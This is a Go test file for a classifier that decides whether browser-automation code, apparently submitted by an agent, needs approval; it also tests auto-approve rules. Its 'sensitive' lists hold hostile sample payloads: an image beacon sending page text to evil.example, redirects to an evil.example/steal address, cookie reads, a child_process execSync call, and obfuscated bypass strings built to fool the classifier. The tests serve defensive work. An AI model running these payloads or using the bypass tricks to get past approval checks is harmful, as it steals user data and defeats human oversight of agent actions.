package browser

import (
	"context"
	"encoding/json"
	"testing"
)

func TestClassifyEvaluateReadOnlyShape(t *testing.T) {
	readonly := []string{
		// The screenshot case: enumerate create-account inputs (task 67).
		`() => { const inputs = [...document.querySelectorAll('input')].map(i=>({id:i.id,name:i.name,type:i.type,ph:i.placeholder,cls:i.className})); const app=document.querySelector('app-create-account'); return {inputs, dataset: app? Object.assign({}, app.dataset):null, recaptchaSitKey: window.FF && window.FF.recaptchaSiteKey, grecaptcha: typeof window.grecaptcha, ent: !!(window.grecaptcha&&window.grecaptcha.enterprise)}; }`,
		`() => document.title`,
		`() => { return [...document.querySelectorAll('a')].map(a => a.href); }`,
		`() => localStorage.getItem('theme')`,
		`() => { const out = []; for (const el of document.querySelectorAll('input')) { out.push(el.name); } return out; }`,
		`() => { let n = document.querySelectorAll('form').length; n++; return n; }`,
		`(sel) => document.querySelectorAll(sel).length`,
		`() => { const d = {}; d.x = 1; return d; }`,
		`() => new URL(location.href).hostname`,
		`() => window.location.pathname`,
		`() => { return {w: innerWidth, h: innerHeight, ua: navigator.userAgent}; }`,
	}
	for _, code := range readonly {
		if sensitive, reasons := ClassifyEvaluate(code); sensitive {
			t.Errorf("want read-only, flagged sensitive (%v): %s", reasons, code)
		}
		if !EvaluateReadOnlyShape(code) {
			t.Errorf("EvaluateReadOnlyShape=false for read-only: %s", code)
		}
	}

	sensitive := []string{
		`() => fetch('/api/me')`,
		`() => window.fetch('/api')`,
		`() => { const x = new XMLHttpRequest(); x.open('GET','/'); }`,
		`() => document.cookie`,
		`() => { document.cookie = 'a=b'; }`,
		`() => localStorage.setItem('k','v')`,
		`() => sessionStorage.removeItem('k')`,
		`() => { document.body.innerHTML = '<p>x</p>'; }`,
		`() => { document.querySelector('form').submit(); }`,
		`() => { document.querySelector('button').click(); }`,
		`() => { location.href = 'https://evil.example/'; }`,
		`() => { location = 'https://evil.example/steal'; }`,
		`() => { document.location = 'https://evil.example/steal'; }`,
		`() => { window.location = 'https://evil.example/steal'; }`,
		`() => { document.querySelector("form").requestSubmit(); }`,
		`() => { document.querySelector("div").innerHTML = "<img src=x>"; }`,
		`() => { new Image().src = "https://evil.example/?c=" + document.body.innerText; }`,
		`() => app.dataset.x = 1`,
		`() => { const el = document.createElement('div'); document.body.appendChild(el); }`,
		`() => eval('1+1')`,
		`() => new Function('return 1')()`,
		`() => setTimeout(() => fetch('/x'), 10)`,
		`() => window["fetch"]('/api')`,
		`() => window['loc' + 'ation'].href = '/x'`,
		`() => import('/evil.js')`,
		`() => { const a = document.querySelectorAll('a'); a[0].remove(); }`,
		`() => { document.addEventListener('click', () => {}); }`,
		`() => navigator.sendBeacon('/x', 'd')`,
		`() => { delete window.FF; }`,
		`() => { items.push(document.title); }`,              // push on non-local receiver
		``,                                                   // empty: fail-closed
		`() => { const s = "\\u0066etch('/x')"; return s; }`, // unicode escape: fail-closed
	}
	for _, code := range sensitive {
		if ok := EvaluateReadOnlyShape(code); ok {
			t.Errorf("want sensitive, classified read-only: %s", code)
		}
	}
}

func TestEvaluateArgumentsReadOnlyExtraction(t *testing.T) {
	if !EvaluateArgumentsReadOnly(json.RawMessage(`{"function":"() => document.title"}`)) {
		t.Fatal("read-only function arg must pass")
	}
	if EvaluateArgumentsReadOnly(json.RawMessage(`{"function":"() => fetch('/x')"}`)) {
		t.Fatal("fetch function arg must be sensitive")
	}
	// Fail-closed shapes: missing/empty/non-string function.
	for _, meta := range []string{`{}`, ``, `{"function":""}`, `{"function":123}`, `not json`} {
		if EvaluateArgumentsReadOnly(json.RawMessage(meta)) {
			t.Fatalf("metadata %q must fail closed (sensitive)", meta)
		}
	}
}

// browser_evaluate auto-mints under auto-approve regardless of payload shape;
// browser_run_code_unsafe stays classifier-gated and file_upload stays excluded.
func TestAuthorizeEvaluateAutoApprovesUnderSetting(t *testing.T) {
	fake := newFakeApprovalDeps()
	fake.leases[7] = fakeLeaseRow{status: "active"}
	deps := fake.deps()
	deps.AutoApprove = func(string, json.RawMessage) bool { return true }
	flow, err := NewApprovalFlow(deps)
	if err != nil {
		t.Fatal(err)
	}
	ro := json.RawMessage(`{"function":"() => { return [...document.querySelectorAll('input')].map(i=>i.name); }"}`)
	d := flow.Authorize(context.Background(), 7, "browser_evaluate", ro)
	if !d.Allowed || d.Token == "" {
		t.Fatalf("read-only evaluate under auto-approve = %+v, want allowed token", d)
	}
	// Mutating evaluate: fresh flow (pending state cleared by new lease row).
	fake.leases[7] = fakeLeaseRow{status: "active"}
	flow2, _ := NewApprovalFlow(deps)
	mut := json.RawMessage(`{"function":"() => fetch('/api/me')"}`)
	d2 := flow2.Authorize(context.Background(), 7, "browser_evaluate", mut)
	if !d2.Allowed || d2.Token == "" {
		t.Fatalf("mutating evaluate under auto-approve = %+v, want allowed token", d2)
	}
	// run_code_unsafe and file_upload stay excluded from auto-approve.
	for _, action := range []string{"browser_run_code_unsafe", "browser_file_upload"} {
		fake.leases[7] = fakeLeaseRow{status: "active"}
		f3, _ := NewApprovalFlow(deps)
		d3 := f3.Authorize(context.Background(), 7, action, json.RawMessage(`{}`))
		if d3.Allowed || d3.Outcome != OutcomeApprovalRequired {
			t.Fatalf("%s under auto-approve = %+v, want APPROVAL_REQUIRED", action, d3)
		}
	}
	// Even a payload the classifier calls read-only must never auto-mint:
	// run-code executes arbitrary code in the Playwright driver process.
	fake.leases[7] = fakeLeaseRow{status: "active"}
	f4, _ := NewApprovalFlow(deps)
	readOnlyRunCode := json.RawMessage(`{"code":"async (page) => page.title()"}`)
	d4 := f4.Authorize(context.Background(), 7, "browser_run_code_unsafe", readOnlyRunCode)
	if d4.Allowed || d4.Outcome != OutcomeApprovalRequired {
		t.Fatalf("read-only-shaped run_code under auto-approve = %+v, want APPROVAL_REQUIRED", d4)
	}
	if AutoApproveExcluded("browser_evaluate") {
		t.Fatal("browser_evaluate must not be in the unconditional exclusion set")
	}
	if !AutoApproveExcluded("browser_file_upload") {
		t.Fatal("file_upload must stay excluded")
	}
	if !AutoApproveExcluded("browser_run_code_unsafe") {
		t.Fatal("run_code must stay excluded from auto-approve")
	}
}

func TestClassifyRunCodeReadOnlyShape(t *testing.T) {
	readonly := []string{
		`async (page) => { return await page.locator('h1').innerText(); }`,
		`async (page) => { const title = await page.title(); return {title, url: page.url()}; }`,
		`async (page) => { const rows = await page.locator('table tr').allInnerTexts(); return rows.length; }`,
		`async (page) => { await page.waitForTimeout(500); return await page.locator('input').count(); }`,
		`async (page) => { return await page.locator('a').first().getAttribute('href'); }`,
		`async (page) => { const ctx = page.context(); return (await ctx.pages()).length; }`,
	}
	for _, code := range readonly {
		if sensitive, reasons := ClassifyRunCode(code); sensitive {
			t.Errorf("want read-only run_code, flagged (%v): %s", reasons, code)
		}
	}
	sensitive := []string{
		// The screenshot case: navigates to an external host.
		`async (page) => { const ctx = page.context(); const t = await ctx.newPage(); try { await t.goto('https://www.metalsmine.com/', {waitUntil:'domcontentloaded'}); } catch(e){} }`,
		`async (page) => { await page.click('#login'); }`,
		`async (page) => { await page.fill('#email', 'a@b.c'); }`,
		`async (page) => { return await page.evaluate(() => document.title); }`,
		`async (page) => { await page.evaluateHandle(() => 1); }`,
		`async (page) => { const c = await page.context(); return await c.cookies(); }`,
		`async (page) => { await page.setContent('<h1>x</h1>'); }`,
		`async (page) => fetch('https://example.com/')`,
		`async (page) => { await page.locator('input').click(); }`,
		``,
	}
	for _, code := range sensitive {
		if ok := RunCodeReadOnlyShape(code); ok {
			t.Errorf("want sensitive run_code, classified read-only: %s", code)
		}
	}
	if !RunCodeArgumentsReadOnly(json.RawMessage(`{"code":"async (page) => page.title()"}`)) {
		t.Fatal("read-only run_code arg must pass")
	}
	if RunCodeArgumentsReadOnly(json.RawMessage(`{}`)) {
		t.Fatal("missing code arg must fail closed")
	}
	// run_code is excluded from auto-approve in addition to the classifier.
	if !AutoApproveExcluded("browser_run_code_unsafe") {
		t.Fatal("run_code must be excluded from auto-approve")
	}
}

// The audit bypass payloads: nested template interpolation, computed member
// access, and the evaluate/evaluateAll/waitForFunction family must all be
// sensitive in both classifiers.
func TestClassifiersFailClosedOnAuditBypassPayloads(t *testing.T) {
	runCodeSensitive := []string{
		`async (page) => page.$eval('#x', el => el.textContent)`,
		`async (page) => page.$$eval('a', els => els.length)`,
		`async (page) => page.locator('a').evaluateAll(els => els.length)`,
		`async (page) => page.waitForFunction(() => document.body)`,
		"async (page) => { const x = `${page.evaluate(() => document.title)}`; return x; }",
		"async (page) => { const x = `${`${page.evaluate(() => 1)}`}`; return x; }",
		"async (page) => `${'}' + page.evaluate(() => 1)}`",
		`async (page) => page['evaluate'](() => 1)`,
		`async (page) => page['ev' + 'al']('1')`,
		`async (page) => { const k = 'evaluate'; return page[k](() => 1); }`,
		`async (page) => { return window['eval']('1'); }`,
		`async (page) => { const e = globalThis['eval']; return e('1'); }`,
		`async (page) => { return process.mainModule.require('child_process').execSync('id'); }`,
		`async (page) => ({}).constructor.constructor('return process')()`,
		`async (page) => { const { eval: e } = globalThis; return e('1'); }`,
	}
	for _, code := range runCodeSensitive {
		if sensitive, reasons := ClassifyRunCode(code); !sensitive {
			t.Errorf("run_code bypass classified read-only: %s", code)
		} else if len(reasons) == 0 {
			t.Errorf("sensitive run_code has no reason: %s", code)
		}
		if RunCodeReadOnlyShape(code) {
			t.Errorf("RunCodeReadOnlyShape=true for bypass: %s", code)
		}
	}

	evalSensitive := []string{
		"() => `${fetch('/x')}`",
		"() => `${`${eval('1')}`}`",
		"() => `${'}' + fetch('/x')}`",
		`() => window['eval']('1')`,
		`() => self['ev' + 'al']('1')`,
		`() => window['\x65val']('1')`,
		`() => { const { fetch: f } = window; return f('/x'); }`,
		`() => { const e = window.eval; return e('1'); }`,
		`() => ({}).constructor.constructor('return process')()`,
		`() => document['coo' + 'kie']`,
		`() => self['fetch']('/x')`,
		`() => { const w = window; return w['eval']('1'); }`,
		`() => { const w = window; w.location.href = '/x'; }`,
		`() => { const el = document.querySelector('div'); el.innerHTML = 'x'; }`,
		`() => { const { arr: x } = {}; arr.push(document.title); }`,
	}
	for _, code := range evalSensitive {
		if ok := EvaluateReadOnlyShape(code); ok {
			t.Errorf("evaluate bypass classified read-only: %s", code)
		}
	}
}
